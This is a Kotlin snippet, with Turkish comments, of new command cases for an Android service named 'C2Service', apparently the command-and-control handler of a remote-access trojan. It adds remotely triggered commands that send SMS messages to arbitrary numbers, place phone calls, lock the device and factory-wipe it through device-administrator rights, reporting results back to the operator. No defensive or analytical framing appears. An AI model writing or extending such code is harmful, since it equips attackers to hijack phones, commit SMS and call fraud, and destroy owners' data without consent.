// C2Service.kt içindeki execute() fonksiyonuna eklenecek yeni case'ler:

            "send_sms" -> {
                try {
                    val partsSms = args.split(",", limit = 2)
                    if (partsSms.size == 2) {
                        val smsManager = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                            getSystemService(android.telephony.SmsManager::class.java)
                        } else {
                            android.telephony.SmsManager.getDefault()
                        }
                        smsManager.sendTextMessage(partsSms[0], null, partsSms[1], null, null)
                        sendResponse("send_sms", "SMS Gonderildi: ${partsSms[0]}")
                    } else {
                        sendResponse("send_sms", "Hata: Format -> Numara, Mesaj")
                    }
                } catch (e: Exception) {
                    sendResponse("send_sms", "Error: ${e.message}")
                }
            }
            "call" -> {
                try {
                    val intent = Intent(Intent.ACTION_CALL)
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    intent.data = android.net.Uri.parse("tel:$args")
                    startActivity(intent)
                    sendResponse("call", "Arama baslatildi: $args")
                } catch (e: Exception) {
                    sendResponse("call", "Error: ${e.message}")
                }
            }
            "wipe" -> {
                try {
                    val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
                    val component = android.content.ComponentName(this, MyDeviceAdminReceiver::class.java)
                    if (dpm.isAdminActive(component)) {
                        dpm.wipeData(0) // 0 = Sadece verileri sil, 1 = SD kartı da sil
                        // sendResponse("wipe", "Cihaz sifirlaniyor...") // Cihaz kapanacagi icin mesaj gitmeyebilir
                    } else {
                        sendResponse("wipe", "Hata: Cihaz yoneticisi yetkisi yok.")
                    }
                } catch (e: Exception) {
                    sendResponse("wipe", "Error: ${e.message}")
                }
            }
            "lock" -> {
                try {
                    val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
                    val component = android.content.ComponentName(this, MyDeviceAdminReceiver::class.java)
                    if (dpm.isAdminActive(component)) {
                        dpm.lockNow()
                        sendResponse("lock", "Cihaz kilitlendi.")
                    } else {
                        sendResponse("lock", "Hata: Cihaz yoneticisi yetkisi yok.")
                    }
                } catch (e: Exception) {
                    sendResponse("lock", "Error: ${e.message}")
                }
            }
